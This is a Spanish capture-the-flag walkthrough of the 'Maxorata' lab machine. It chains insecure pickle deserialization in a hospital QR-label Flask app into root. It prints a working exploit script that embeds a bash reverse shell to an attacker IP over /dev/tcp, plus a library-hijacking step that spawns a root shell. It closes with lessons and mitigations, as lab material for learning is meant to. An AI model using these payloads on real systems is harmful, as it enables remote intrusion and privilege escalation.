## Información General

| Campo             | Valor             |
| ----------------- | ----------------- |
| Máquina           | Maxorata          |
| Plataforma        | TheHackersLabs    |
| Dificultad        | Facil             |
| IP objetivo       | 192.168.241.178   |
| Sistema operativo | Linux (Debian 12) |
| Fecha             | 12/12/2026        |
| Usuario obtenido  | ecabrera          |
| Root              | Sí                |

---
## Resumen del Ataque

La máquina es una plataforma de generación y reimpresión de etiquetas QR para un hospital. La aplicación Flask de la web en el puerto 5000 deserializa con `pickle` el contenido de una imagen QR subida por el usuario. Un backup de `app.py` expuesto en `/backup/` reveló el código y el fallo. Con un QR malicioso se obtuvo ejecución de comandos como `maxoqr`. Después, unas credenciales SMTP en `config.ini` permitieron cambiar a `ecabrera`, y un `sudo` sin contraseña sobre un script que importa un módulo editable por el grupo llevó a root.

---
## Técnicas Usadas

- Enumeración de puertos y servicios (Nmap)
- Descubrimiento de contenido web (dirsearch)
- Deserialización insegura de `pickle` (CWE-502)
- Generación de payload con `qrcode` y lectura con `zbarimg`
- Reverse shell y estabilización de TTY
- Búsqueda de credenciales en ficheros de configuración
- Escalada de privilegios mediante _library hijacking_ con `sudo` NOPASSWD

---
## Desarrollo

1. Escaneo de puertos

```bash
sudo nmap -p- -sS -open --min-rate 5000 -vvv -n -Pn -oN port 192.168.241.178
```

![](images/IMG-20261213134126049.png)

2. Enumeración de versiones de servicio

```bash
nmap -p 22,80,5000 -sC -sV -oN allport 192.168.241.178
```

![](images/IMG-20261213134126286.png)

El puerto 5000 aloja la aplicación MaxoQR, con las secciones **generar** (`/generar`) y **reimprimir** (`/reimprimir`).

```bash
http://192.168.241.178:5000/
```

Nos encontramos con una plataforma de generación de códigos **QR** para un centro hospitalario.

![](images/IMG-20261213134126675.png)

Revisando las web encontramos dos apartados, generar y reimprimir.

```bash
http://192.168.241.178:5000/generar
```

En **generar** podemos crear un código QR con los datos que proporcionemos.

![](images/IMG-20261213134126898.png)

![](images/IMG-20261213134127090.png)

```bash
http://192.168.241.178:5000/reimprimir
```

En **reimprimir** podemos subir un código QR en formato png para extraer la información del paciente.

![](images/IMG-20261213134127266.png)

3. Descubrimiento de contenido

```bash
dirsearch -u http://192.168.241.178:5000/ --exclude-status 403,404,500 -e php,txt,html
```

![](images/IMG-20261213134127451.png)

En `/backup/` se encuentra `app.py.bak`, que contiene el código fuente de la aplicación.

```bash
http://192.168.241.178:5000/backup/
```

![](images/IMG-20261213134127615.png)

4. Análisis del código: deserialización insegura

El código de `/generar` serializa los datos del paciente con `pickle` y los codifica en Base64 dentro del QR. La ruta `/reimprimir` lee el QR subido, decodifica el Base64 y hace `pickle.loads()` sobre el resultado, sin validar nada. Esto permite ejecutar código arbitrario.

```bash
cat app.py.bak 
```

```bash
import base64, pickle, subprocess, tempfile, os, uuid
from datetime import datetime
from flask import Flask, request, render_template, send_from_directory

app = Flask(__name__)
BASE = os.path.dirname(os.path.abspath(__file__))

@app.route("/")
def index():
    return render_template("index.html")

@app.route("/generar", methods=["GET", "POST"])
def generar():
    if request.method == "GET":
        return render_template("generar.html")

    etiqueta = {
        "paciente":   request.form.get("paciente", ""),
        "nhc":        request.form.get("nhc", ""),
        "habitacion": request.form.get("habitacion", ""),
        "servicio":   request.form.get("servicio", ""),
        "emitida":    datetime.now().strftime("%d/%m/%Y %H:%M"),
    }
    payload = base64.b64encode(pickle.dumps(etiqueta)).decode()

    import qrcode
    nombre = f"{uuid.uuid4().hex}.png"
    qrcode.make(payload).save(os.path.join(BASE, "static", "qr", nombre))

    return render_template("generar.html", qr=nombre,
                           payload=payload, etiqueta=etiqueta)

@app.route("/reimprimir", methods=["GET", "POST"])
def reimprimir():
    if request.method == "GET":
        return render_template("reimprimir.html")

    f = request.files.get("etiqueta")
    if not f or not f.filename:
        return render_template("reimprimir.html",
                               error="Debe adjuntar la imagen de la etiqueta.")

    fd, path = tempfile.mkstemp(suffix=".png")
    os.close(fd)
    f.save(path)
    try:
        r = subprocess.run(["zbarimg", "-q", "--raw", path],
                           capture_output=True, text=True, timeout=10)
        data = r.stdout.strip()
        if not data:
            return render_template("reimprimir.html",
                                   error="No se ha podido leer el codigo QR.")
        etiqueta = pickle.loads(base64.b64decode(data))
        return render_template("reimprimir.html", etiqueta=etiqueta)
    except Exception as e:
        return render_template("reimprimir.html",
                               error=f"Etiqueta corrupta: {e}")
    finally:
        os.unlink(path)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
```

5. Creación del payload

```bash
cat > gen.py << 'EOF'
import pickle
import base64
import os
import qrcode

class Exploit:
    def __reduce__(self):
        return (os.system, ("bash -c 'bash -i >& /dev/tcp/192.168.241.130/1234 0>&1'",))

payload = base64.b64encode(pickle.dumps(Exploit())).decode()

qrcode.make(payload).save("poc.png")

print(payload)
EOF
```

Con `zbarimg` se comprueba que el QR se decodifica correctamente antes de subirlo.

```bash
python3 -m venv ~/venvs/qr
source ~/venvs/qr/bin/activate
pip install "qrcode[pil]"
python3 gen.py
file poc.png
zbarimg -q --raw poc.png
```

6. Ejecución remota y shell inicial

```bash
nc -lvnp 1234
```

![](images/IMG-20261213134127788.png)

Al subir `poc.png` en `/reimprimir` obtenemos una shell

Estabilización de la TTY:

```bash
script /dev/null -c bash
ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 33 columns 144
```

7. Credenciales en configuración

```bash
maxoqr@TheHackersLabs-Maxorata:~$ pwd
/opt/maxoqr
```

```bash
maxoqr@TheHackersLabs-Maxorata:~$ cat config.ini
```

![](images/IMG-20261213134127955.png)

La sección `[smtp]` contiene `usuario = ecabrera` y una contraseña en texto plano. Con ella se cambia de usuario:

```bash
maxoqr@TheHackersLabs-Maxorata:~$ su ecabrera
```

```bash
ecabrera@TheHackersLabs-Maxorata:/opt/maxoqr$ cd /home
```

```bash
ecabrera@TheHackersLabs-Maxorata:/home$ cd ecabrera/
```

```bash
ecabrera@TheHackersLabs-Maxorata:~$ cat user.txt 
```

![](images/IMG-20261213134128116.png)

8. Escalada a root

```bash
ecabrera@TheHackersLabs-Maxorata:~$ sudo -l
```

![](images/IMG-20261213134128287.png)

El script `backup_etiquetas.py` importa `qrutils` desde `/opt/maxorata/lib`, y ese directorio es escribible por el grupo `ecabrera`:

```bash
ecabrera@TheHackersLabs-Maxorata:~$ cd /opt/maxorata
```

```bash
ecabrera@TheHackersLabs-Maxorata:/opt/maxorata$ ls -la
```

![](images/IMG-20261213134128422.png)

```bash
ecabrera@TheHackersLabs-Maxorata:/opt/maxorata$ cat backup_etiquetas.py
```

![](images/IMG-20261213134128659.png)

```bash
ecabrera@TheHackersLabs-Maxorata:/opt/maxorata$ cd lib/
```

```bash
ecabrera@TheHackersLabs-Maxorata:/opt/maxorata/lib$ ls
qrutils.py
```

![](images/IMG-20261213134128825.png)

```bash
ecabrera@TheHackersLabs-Maxorata:/opt/maxorata/lib$ cat qrutils.py
```

![](images/IMG-20261213134129092.png)

```bash
ecabrera@TheHackersLabs-Maxorata:/opt/maxorata/lib$ ls -la
```

![](images/IMG-20261213134129283.png)

Como `qrutils.py` se importa como root, basta con añadir una llamada que ejecute una shell privilegiada:

```bash
import os
os.system('bash -p')
```

```bash
ecabrera@TheHackersLabs-Maxorata:/opt/maxorata/lib$ nano qrutils.py
```

![](images/IMG-20261213134129453.png)

```bash
ecabrera@TheHackersLabs-Maxorata:/opt/maxorata/lib$ sudo /usr/bin/python3 /opt/maxorata/backup_etiquetas.py
```

```bash
root@TheHackersLabs-Maxorata:/opt/maxorata/lib# cd /root
```

```bash
root@TheHackersLabs-Maxorata:~# cat root.txt 
```

![](images/IMG-20261213134129602.png)

---
## Lecciones Aprendidas

- Nunca llamar a `pickle.loads()` sobre datos que controla el usuario. Es equivalente a ejecutar código arbitrario.
- Un backup del código (`.bak`) dentro del directorio web expone la lógica interna y los fallos. Los ficheros de copia deben quedar fuera del alcance del servidor web.
- Las credenciales en texto plano en ficheros de configuración son un vector clásico de movimiento lateral.
- Un `sudo` NOPASSWD sobre un script es peligroso si cualquiera de sus dependencias importadas es escribible por un usuario sin privilegios.

---
## Medidas de Mitigación

- Sustituir `pickle` por un formato de datos seguro como JSON, validando el esquema con una librería como `pydantic` o `marshmallow`.
- Eliminar los backups del directorio público y bloquear el acceso a extensiones como `.bak`, `.old` o `.swp`.
- Guardar las credenciales en un gestor de secretos o en variables de entorno con permisos restringidos, nunca en texto plano dentro del código o la configuración.
- Aplicar el principio de mínimo privilegio: que los directorios de librerías usadas por procesos root sean propiedad de root y no escribibles por grupos de usuarios.
- Sustituir la regla `sudo` por una lista de comandos con argumentos fijos y rutas absolutas, sin dependencias modificables.
